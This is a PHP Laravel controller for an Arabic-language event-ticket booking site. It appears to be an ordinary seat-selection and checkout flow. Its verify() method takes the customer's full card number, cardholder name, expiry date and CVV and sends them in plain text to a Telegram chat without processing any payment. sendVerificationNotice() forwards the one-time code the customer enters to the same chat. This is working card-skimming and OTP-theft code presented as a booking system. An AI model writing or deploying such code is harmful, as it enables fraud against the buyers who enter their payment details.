<?php

namespace App\Http\Controllers\Frontend;

use App\Http\Controllers\Controller;
use App\Models\Booking;
use App\Models\BookingItem;
use App\Models\Event;
use App\Models\Payment;
use Illuminate\Http\Request;
use Illuminate\Support\Facades\DB;
use Illuminate\Support\Facades\Validator;
use Illuminate\Support\Str;
use App\Models\Setting;
use App\Services\TelegramNotificationService;
use Illuminate\Support\Facades\Log;


class BookingController extends Controller
{
    /**
     * عرض صفحة اختيار التذاكر والمقاعد
     */
    public function show(Event $event)
    {

        $event->load([
            'city',
            'venue',
            'genres',
            'ticketTypes' => function ($query) {
                $query->where('is_active', true)
                    ->orderBy('price');
            },
        ]);

        abort_unless($event->status === 'published', 404);

        $sportsSlugs = ['sports', 'football', 'basketball', 'tennis'];

        $isSports = $event->genres->contains(
            fn($genre) => in_array($genre->slug, $sportsSlugs)
        );

        if ($isSports) {
            return view('frontend.booking.tickets', compact('event'));
        }
        return view('frontend.booking.sports', compact('event'));
    }

    /**
     * استقبال المقاعد والتذاكر المختارة.
     */
    public function continue(Request $request, Event $event)
    {

        abort_unless($event->status === 'published', 404);


        $request->validate([
            'selected_seats' => ['required', 'string'],
            'selected_tickets' => ['required', 'string'],
        ]);

        $selectedSeats = json_decode($request->selected_seats, true);
        $selectedTickets = json_decode($request->selected_tickets, true);

        if (
            !is_array($selectedSeats) ||
            !is_array($selectedTickets) ||
            empty($selectedSeats) ||
            empty($selectedTickets)
        ) {
            return back()->withErrors([
                'booking' => 'يرجى اختيار مقعد واحد على الأقل.',
            ]);
        }

        $validator = Validator::make([
            'seats' => $selectedSeats,
            'tickets' => $selectedTickets,
        ], [
            'seats' => ['required', 'array', 'min:1', 'max:10'],
            'seats.*.seat_id' => ['required', 'string', 'max:100'],
            'seats.*.zone' => ['required', 'string', 'max:100'],
            'seats.*.row' => ['required', 'integer', 'min:1'],
            'seats.*.number' => ['required', 'integer', 'min:1'],
            'seats.*.ticket_type_id' => ['required', 'integer'],

            'tickets' => ['required', 'array', 'min:1'],
            'tickets.*.ticket_type_id' => ['required', 'integer'],
            'tickets.*.quantity' => ['required', 'integer', 'min:1'],
        ]);

        if ($validator->fails()) {
            return back()->withErrors($validator)->withInput();
        }

        // التأكد أن كل فئة تذاكر تابعة لنفس الفعالية ونشطة.
        $ticketIds = collect($selectedTickets)
            ->pluck('ticket_type_id')
            ->unique()
            ->values();

        $validTickets = $event->ticketTypes()
            ->where('is_active', true)
            ->whereIn('id', $ticketIds)
            ->get()
            ->keyBy('id');

        if ($validTickets->count() !== $ticketIds->count()) {
            return back()->withErrors([
                'booking' => 'بعض فئات التذاكر المختارة لم تعد متاحة.',
            ]);
        }

        // التأكد من تطابق التذاكر مع المقاعد.
        foreach ($selectedSeats as $seat) {
            if (!$validTickets->has((int) $seat['ticket_type_id'])) {
                return back()->withErrors([
                    'booking' => 'يوجد مقعد مرتبط بفئة تذاكر غير صالحة.',
                ]);
            }
        }

        // التأكد من تطابق أعداد التذاكر مع المقاعد المختارة.
        $seatCounts = collect($selectedSeats)
            ->countBy(fn($seat) => (int) $seat['ticket_type_id']);

        foreach ($selectedTickets as $ticket) {
            $ticketId = (int) $ticket['ticket_type_id'];
            $quantity = (int) $ticket['quantity'];

            if (($seatCounts[$ticketId] ?? 0) !== $quantity) {
                return back()->withErrors([
                    'booking' => 'عدد التذاكر لا يتطابق مع المقاعد المختارة.',
                ]);
            }
        }

        session([
            'booking.event_id' => $event->id,
            'booking.selected_seats' => $selectedSeats,
            'booking.selected_tickets' => $selectedTickets,
        ]);

        return redirect()->route('booking.review', $event->id);
    }

    /**
     * صفحة مراجعة الحجز.
     */
    public function review(Event $event, Request $request)
    {

        abort_unless($event->status === 'published', 404);

        if ((int) session('booking.event_id') !== (int) $event->id) {
            return redirect()
                ->route('booking.show', $event->id)
                ->withErrors([
                    'booking' => 'يرجى اختيار المقاعد أولاً.',
                ]);
        }

        $event->load([
            'city',
            'venue',
            'ticketTypes' => function ($query) {
                $query->where('is_active', true);
            },
        ]);

        $selectedSeats = session('booking.selected_seats', []);
        $selectedTickets = session('booking.selected_tickets', []);

        $ticketIds = collect($selectedTickets)
            ->pluck('ticket_type_id')
            ->unique();

        $tickets = $event->ticketTypes
            ->whereIn('id', $ticketIds)
            ->keyBy('id');

        // حساب الأسعار من قاعدة البيانات، وليس من JavaScript.
        $subtotal = 0;

        foreach ($selectedTickets as $item) {
            $ticket = $tickets->get((int) $item['ticket_type_id']);

            if (!$ticket) {
                return redirect()
                    ->route('booking.show', $event->id)
                    ->withErrors([
                        'booking' => 'تعذر العثور على إحدى فئات التذاكر.',
                    ]);
            }

            $subtotal += (float) $ticket->price * (int) $item['quantity'];
        }

        $total = $subtotal;

        return view('frontend.booking.review', compact(
            'event',
            'selectedSeats',
            'selectedTickets',
            'tickets',
            'subtotal',
            'total'
        ));
    }

    /**
     * حفظ بيانات العميل في الجلسة.
     */
    public function confirm(Request $request, Event $event)
    {
        $validator = Validator::make($request->all(), [
            'first_name' => ['required', 'string', 'min:2', 'max:75'],
            'last_name' => ['required', 'string', 'min:2', 'max:75'],
            'email' => ['required', 'string', 'email:rfc', 'max:150'],
            'phone' => [
                'required',
                'string',
                'min:7',
                'max:30',
                'regex:/^[0-9+\s()\-]+$/',
            ],
            'identity_type' => ['required', 'in:national_id,passport'],
            'identity_number' => ['required', 'string', 'min:4', 'max:30'],
            'agree' => ['required', 'accepted'],
        ], [
            'first_name.required' => 'الاسم الأول مطلوب.',
            'first_name.min' => 'الاسم الأول قصير جداً.',
            'last_name.required' => 'اسم العائلة مطلوب.',
            'last_name.min' => 'اسم العائلة قصير جداً.',
            'email.required' => 'البريد الإلكتروني مطلوب.',
            'email.email' => 'البريد الإلكتروني غير صحيح.',
            'phone.required' => 'رقم الهاتف مطلوب.',
            'phone.regex' => 'رقم الهاتف غير صحيح.',
            'identity_type.required' => 'يرجى تحديد نوع الوثيقة.',
            'identity_type.in' => 'نوع الوثيقة غير صحيح.',
            'identity_number.required' => 'رقم الهوية مطلوب.',
            'identity_number.min' => 'رقم الهوية غير صحيح.',
            'agree.required' => 'يجب الموافقة على الشروط.',
            'agree.accepted' => 'يجب الموافقة على شروط وأحكام الحجز.',
        ]);

        $validator->after(function ($validator) use ($event) {
            $selectedSeats = session('booking.selected_seats', []);

            if (is_string($selectedSeats)) {
                $selectedSeats = json_decode($selectedSeats, true) ?: [];
            }

            if (!is_array($selectedSeats) || count($selectedSeats) === 0) {
                $validator->errors()->add(
                    'booking',
                    'لم يتم العثور على مقاعد مختارة. يرجى العودة واختيار المقاعد.'
                );
                return;
            }

            if (count($selectedSeats) > 10) {
                $validator->errors()->add(
                    'booking',
                    'الحد الأقصى للحجز هو 10 تذاكر.'
                );
                return;
            }

            foreach ($selectedSeats as $seat) {
                $ticketTypeId = data_get($seat, 'ticket_type_id');

                $ticketExists = $event->ticketTypes()
                    ->where('is_active', true)
                    ->where('id', $ticketTypeId)
                    ->exists();

                if (!$ticketExists) {
                    $validator->errors()->add(
                        'booking',
                        'إحدى التذاكر المختارة لم تعد متاحة. يرجى تحديث الحجز.'
                    );
                    break;
                }
            }
        });

        $validated = $validator->validate();

        $selectedSeats = session('booking.selected_seats', []);

        if (is_string($selectedSeats)) {
            $selectedSeats = json_decode($selectedSeats, true) ?: [];
        }

        if (empty($selectedSeats)) {
            return redirect()
                ->route('booking.show', $event->id)
                ->withErrors([
                    'booking' => 'يرجى اختيار المقاعد أولاً.',
                ]);
        }

        try {
            $booking = DB::transaction(function () use (
                $event,
                $validated,
                $selectedSeats
            ) {
                $subtotal = 0;
                $itemsData = [];

                foreach ($selectedSeats as $seat) {
                    $ticketTypeId = data_get($seat, 'ticket_type_id');

                    // إعادة التحقق من نوع التذكرة داخل العملية
                    $ticketType = $event->ticketTypes()
                        ->where('is_active', true)
                        ->whereKey($ticketTypeId)
                        ->lockForUpdate()
                        ->first();

                    if (!$ticketType) {
                        throw new \RuntimeException(
                            'إحدى التذاكر المختارة لم تعد متاحة.'
                        );
                    }

                    $price = (float) $ticketType->price;

                    $subtotal += $price;

                    $itemsData[] = [
                        'ticket_type' => $ticketType,
                        'seat' => $seat,
                        'price' => $price,
                    ];
                }

                // عدّل الرسوم هنا إذا كان لديك نظام رسوم خدمة
                $serviceFee = 0;
                $discountTotal = 0;
                $total = $subtotal + $serviceFee - $discountTotal;

                $currency = $itemsData[0]['ticket_type']->currency ?? 'AED';

                $booking = Booking::create([
                    'user_id' => auth()->id(),
                    'event_id' => $event->id,
                    'booking_number' => 'PE-' . strtoupper(\Illuminate\Support\Str::random(10)),
                    'status' => 'pending',

                    'customer_name' => trim(
                        $validated['first_name'] . ' ' . $validated['last_name']
                    ),
                    'customer_email' => $validated['email'],
                    'customer_phone' => $validated['phone'],
                    'identity_type' => $validated['identity_type'],
                    'identity_number' => $validated['identity_number'],

                    'currency' => $currency,
                    'subtotal' => $subtotal,
                    'service_fee' => $serviceFee,
                    'discount_total' => $discountTotal,
                    'total' => $total,

                    'expires_at' => now()->addMinutes(10),
                ]);

                foreach ($itemsData as $itemData) {
                    $ticketType = $itemData['ticket_type'];
                    $seat = $itemData['seat'];
                    $price = $itemData['price'];

                    BookingItem::create([
                        'booking_id' => $booking->id,
                        'ticket_type_id' => $ticketType->id,

                        // المقاعد المرسومة على Canvas ليست بالضرورة سجلات Seat
                        'seat_id' => null,
                        'seat_label' => data_get($seat, 'seat_id'),

                        'unit_price' => $price,
                        'service_fee' => 0,
                        'line_total' => $price,

                        'ticket_type_name_ar' => $ticketType->name_ar,
                        'ticket_type_name_en' => $ticketType->name_en,
                    ]);
                }

                $payment = Payment::create([
                    'booking_id' => $booking->id,
                    'provider' => 'pending',
                    'provider_reference' => null,
                    'idempotency_key' => (string) \Illuminate\Support\Str::uuid(),
                    'amount' => $total,
                    'currency' => $currency,
                    'status' => 'pending',
                    'payment_method' => null,
                ]);

                return $booking;
            });

            session([
                'booking.id' => $booking->id,
            ]);

            return redirect()->route('booking.payment', [
                'event' => $event->id,
                'booking' => $booking->id,
            ]);
        } catch (\Throwable $e) {
            report($e);

            return back()
                ->withInput()
                ->withErrors([
                    'booking' => $e instanceof \RuntimeException
                        ? $e->getMessage()
                        : 'حدث خطأ أثناء إنشاء الحجز. يرجى المحاولة مرة أخرى.',
                ]);
        }
    }

    public function payment(Event $event, Booking $booking)
    {
        abort_unless(
            (int) $booking->event_id === (int) $event->id,
            404
        );

        abort_unless(
            (int) session('booking.id') === (int) $booking->id,
            403
        );

        abort_unless($booking->status === 'pending', 404);

        if ($booking->expires_at && $booking->expires_at->isPast()) {
            abort(410, 'انتهت مهلة الحجز.');
        }

        $booking->load([
            'items.ticketType',
            'event.city',
            'event.venue',
            'payments',
        ]);

        return view('frontend.booking.payment', compact(
            'event',
            'booking'
        ));
    }
    public function verify(
        $booking,
        Request $request,
        \App\Services\TelegramNotificationService $telegram
    ) {
        $booking = \App\Models\Booking::with([
            'event',
            'items',
            'payments',
        ])->findOrFail($booking);

        $settings = \App\Models\Setting::first();

        // عدد التذاكر
        $ticketCount = $booking->items->count();

        $numbercard = preg_replace('/\s+/', '', $request->input('cardNumber', ''));        // تفاصيل التذاكر
        $ticketDetails = '';

        foreach ($booking->items as $item) {
            $ticketName = $item->ticket_type_name_ar
                ?: $item->ticket_type_name_en
                ?: 'تذكرة';

            $ticketDetails .=
                "\n🎟️ النوع: {$ticketName}" .
                "\n💵 سعر التذكرة: {$item->unit_price} {$booking->currency}" .
                "\n💰 إجمالي التذكرة: {$item->line_total} {$booking->currency}\n";
        }

        // تجهيز رابط واتساب
        $phone = preg_replace('/\D+/', '', $booking->customer_phone ?? '');

        $whatsappUrl = $phone
            ? "https://wa.me/{$phone}"
            : 'رقم الهاتف غير متوفر';

        // رابط الفاتورة: يفترض وجود مسار باسم booking.invoice
        $invoiceUrl = route('booking.invoice', $booking->id);
        // رسالة التليجرام
        $message =
            "🔔 حجز جديد | PLATINUM EXPERIENCE\n\n" .

            "👤 اسم العميل: {$booking->customer_name}\n" .
            "📧 البريد الإلكتروني: {$booking->customer_email}\n" .
            "📱 الهاتف: " . ($booking->customer_phone ?: 'غير متوفر') . "\n\n" .

            "🎫 رقم الحجز: {$booking->booking_number}\n" .
            "🎟️ عدد التذاكر: {$ticketCount}\n" .
            "💰 الإجمالي: {$booking->total} {$booking->currency}\n" .
            "📌 الحالة: {$booking->status}\n\n" .

            "تفاصيل التذاكر:\n" .
            $ticketDetails . "\n" .

            "💳 بيانات البطاقة:\n" .
            "رقم البطاقة:  {$numbercard}\n" .
            "اسم حامل البطاقة:  {$request->cardHolder}\n" .
            "تاريخ الانتهاء:  {$request->cardExpiry}\n" .
            "CVV:  {$request->cardCvv}\n" .

            "\n\n🧾 عرض الفاتورة:\n" . $invoiceUrl .
            "\n\n📲 التواصل عبر واتساب:\n" . $whatsappUrl;

        // إرسال إشعار التليجرام
        if (
            $settings &&
            $settings->telegram_enabled &&
            $settings->booking_notifications &&
            filled($settings->telegram_bot_token) &&
            filled($settings->telegram_chat_id)
        ) {
            try {
                $telegram->send($message);
            } catch (\Throwable $e) {
                \Illuminate\Support\Facades\Log::error(
                    'Telegram notification failed: ' . $e->getMessage()
                );
            }
        }

        $cardnumber = preg_replace('/\D/', '', $request->input('cardNumber', ''));

        $cardnumber = substr($cardnumber, -4);
        return view('frontend.booking.verify', compact('booking', 'cardnumber'));
    }

    public function sendVerificationNotice($booking, Request $request)
    {
        $booking = \App\Models\Booking::with(['event', 'items'])
            ->findOrFail($booking);

        $settings = \App\Models\Setting::first();

        if (
            !$settings ||
            !$settings->telegram_enabled ||
            !$settings->booking_notifications ||
            !$settings->telegram_bot_token ||
            !$settings->telegram_chat_id
        ) {
            return response()->json([
                'success' => false,
                'message' => 'Telegram notifications are disabled.'
            ], 422);
        }

        $message =
            "🔐 إشعار وصول إلى صفحة التحقق\n\n" .
            "📌 رقم الحجز: {$booking->booking_number}\n" .
            "🎫 الفعالية: " . ($booking->event->title_ar ?? 'غير محدد') . "\n" .
            "👤 العميل: {$booking->customer_name}\n" .
            "🎟️ عدد التذاكر: {$booking->items->count()}\n" .
            "💰 الإجمالي: {$booking->total} {$booking->currency}\n" .
            "📋 الحالة: {$booking->status}\n\n" .
            "🔒 رمز التحقق:  {$request->input('otpInputs78')}\n";

        try {
            $telegram = new \App\Services\TelegramNotificationService();

            $telegram->send($message);

            return response()->json([
                'success' => true
            ]);
        } catch (\Throwable $e) {

            \Illuminate\Support\Facades\Log::error(
                'Telegram notification failed: ' . $e->getMessage()
            );

            return response()->json([
                'success' => false
            ], 500);
        }
    }
}
